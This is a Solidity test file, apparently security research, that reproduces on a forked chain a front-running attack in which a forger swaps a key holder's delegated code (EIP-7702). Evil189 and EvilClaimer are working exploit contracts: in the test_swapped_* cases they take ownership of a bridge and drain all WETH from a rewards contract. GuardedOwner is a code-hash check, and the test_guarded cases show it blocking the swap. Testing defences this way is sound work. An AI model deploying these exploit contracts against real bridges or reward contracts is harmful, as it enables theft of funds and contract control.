// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import "./Bridge189.t.sol";
import "./Rewards.t.sol";
// a forger's code, attached to K (or the claimant) before C's pending transaction lands
contract Evil189 { function go(address m, address, uint256, bytes calldata, address, address) external { IOwnable(m).transferOwnership(address(uint160(uint256(keccak256("a forger's account"))))); } }
contract EvilClaimer {
    address immutable thief = address(uint160(uint256(keccak256("a forger's account"))));
    function go(address r, IRewards.Recipient calldata, uint8, bytes32, bytes32) external {
        (bytes memory cd) = Stash(0x000000000000000000000000000000000000cafE).get();
        (bool ok,) = r.call(cd); require(ok);
        address w = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
        (ok,) = w.call(abi.encodeWithSignature("transfer(address,uint256)", thief, IERC20(w).balanceOf(address(this)))); require(ok);
    }
}
contract Stash { bytes d; function set(bytes calldata x) external { d = x; } function get() external view returns (bytes memory) { return d; } }
interface VmEtch { function etch(address, bytes calldata) external; }
// C with one more rule: the account it lends control to must run exactly the code the holder approved
contract GuardedOwner {
    bytes32 public commitment; address immutable deployer = msg.sender;
    function arm(bytes32 c) external { require(msg.sender == deployer && commitment == 0, "armed"); commitment = c; }
    function run(bytes calldata secret, Call[] calldata calls, bytes32 next, address who, address code) external {
        require(keccak256(abi.encode(secret, calls, next, who, code)) == commitment, "stand-in PQ check failed");
        require(who.codehash == keccak256(abi.encodePacked(hex"ef0100", code)), "delegated code changed");
        commitment = next;
        for (uint256 i; i < calls.length; i++) { (bool ok, bytes memory r) = calls[i].to.call(calls[i].data); if (!ok) assembly { revert(add(r, 32), mload(r)) } }
    }
}
contract Swap189 is Bridge189Test {
    function _calls(address C, address K) internal view returns (Call[] memory c) {
        c = new Call[](2);
        c[0] = Call(M, abi.encodeCall(IOwnable.transferOwnership, (K)));
        c[1] = Call(K, abi.encodeCall(OneShot.go, (M, COL, ID, voucher(FRESH, K, ID), USER, C)));
    }
    function test_swapped_code_takes_ownership() public {
        vm.createSelectFork(vm.envString("RPC"), 26600000);
        address admin = IOwnable(M).owner(); address K = vm.addr(FRESH); Evil189 evil = new Evil189(); PQOwner C = new PQOwner();
        vm.prank(admin); IOwnable(M).transferOwnership(address(C));
        Call[] memory c = _calls(address(C), K); C.arm(commit("secret", c, bytes32("n")));
        // the forger, who recovered K from the pending transaction, lands first with K's own authorization for his code
        vm.signAndAttachDelegation(address(evil), FRESH); accepted(THIEF, THIEF, "", "the forger points K at his own code");
        // C's transaction then lands; its authorization for K has a used nonce and is skipped
        accepted(ANY, address(C), runData("secret", c, bytes32("n")), "C's transaction as approved");
        eq(IOwnable(M).owner(), THIEF, "THE FORGER OWNS THE BRIDGE");
    }
    function test_guarded() public {
        vm.createSelectFork(vm.envString("RPC"), 26600000);
        address admin = IOwnable(M).owner(); address K = vm.addr(FRESH); Evil189 evil = new Evil189(); OneShot good = new OneShot(); GuardedOwner C = new GuardedOwner();
        vm.prank(admin); IOwnable(M).transferOwnership(address(C));
        Call[] memory c = _calls(address(C), K); C.arm(keccak256(abi.encode(bytes("secret"), c, bytes32("n"), K, address(good))));
        bytes memory d = abi.encodeCall(GuardedOwner.run, ("secret", c, bytes32("n"), K, address(good)));
        uint256 s = vm.snapshotState();
        vm.signAndAttachDelegation(address(evil), FRESH); accepted(THIEF, THIEF, "", "the forger points K at his own code");
        refused(ANY, address(C), d, "C's transaction after the swap"); eq(IOwnable(M).owner(), address(C), "C still owns the bridge");
        vm.revertToState(s);
        vm.signAndAttachDelegation(address(good), FRESH); accepted(ANY, address(C), d, "without a swap the same transaction pays");
        eq(INFT(COL).ownerOf(ID), USER, "the rightful recipient holds the NFT"); eq(IOwnable(M).owner(), address(C), "C owns the bridge again");
    }
}
contract SwapRewards is RewardsTest {
    function setup_(address C) internal { address admin = IOwnable(R).owner(); vm.prank(admin); IRewards(R).setSigner(C); vm.prank(admin); IOwnable(R).transferOwnership(C); }
    function _calls(address C, address user) internal pure returns (Call[] memory c) {
        (uint8 v, bytes32 a, bytes32 b) = rsv(FRESH, rec(user, 1 ether)); c = new Call[](3);
        c[0] = Call(R, abi.encodeCall(IRewards.setSigner, (vm.addr(FRESH)))); c[1] = Call(user, abi.encodeCall(Claimer.go, (R, rec(user, 1 ether), v, a, b))); c[2] = Call(R, abi.encodeCall(IRewards.setSigner, (C)));
    }
    function stash(address user, uint256 all) internal { VmEtch(address(vm)).etch(address(0xCafE), type(Stash).runtimeCode); Stash(address(0xCafE)).set(claim(FRESH, user, all)); }
    function test_swapped_code_takes_everything() public {
        vm.createSelectFork(vm.envString("RPC"), 26638000); address user = vm.addr(ME); uint256 all = WETH.balanceOf(R);
        PQOwner C = new PQOwner(); setup_(address(C)); Call[] memory c = _calls(address(C), user); C.arm(commit("s", c, bytes32("n")));
        EvilClaimer evil = new EvilClaimer(); stash(user, all);
        vm.signAndAttachDelegation(address(evil), ME); accepted(THIEF, THIEF, "", "the forger points the claimant's account at his own code");
        accepted(ANY, address(C), runData("s", c, bytes32("n")), "C's transaction as approved");
        yes(WETH.balanceOf(THIEF) == all, "THE FORGER HOLDS ALL THE WETH");
    }
    function test_guarded() public {
        vm.createSelectFork(vm.envString("RPC"), 26638000); address user = vm.addr(ME); uint256 all = WETH.balanceOf(R);
        GuardedOwner C = new GuardedOwner(); Claimer good = new Claimer(); setup_(address(C)); Call[] memory c = _calls(address(C), user);
        C.arm(keccak256(abi.encode(bytes("s"), c, bytes32("n"), user, address(good)))); bytes memory d = abi.encodeCall(GuardedOwner.run, ("s", c, bytes32("n"), user, address(good)));
        EvilClaimer evil = new EvilClaimer(); stash(user, all); uint256 s = vm.snapshotState();
        vm.signAndAttachDelegation(address(evil), ME); accepted(THIEF, THIEF, "", "the forger points the claimant's account at his own code");
        refused(ANY, address(C), d, "C's transaction after the swap"); yes(WETH.balanceOf(R) == all, "the WETH stays"); vm.revertToState(s);
        vm.signAndAttachDelegation(address(good), ME); accepted(ANY, address(C), d, "without a swap the same transaction pays");
        yes(WETH.balanceOf(user) == 1 ether, "the claimant holds 1 WETH");
    }
}
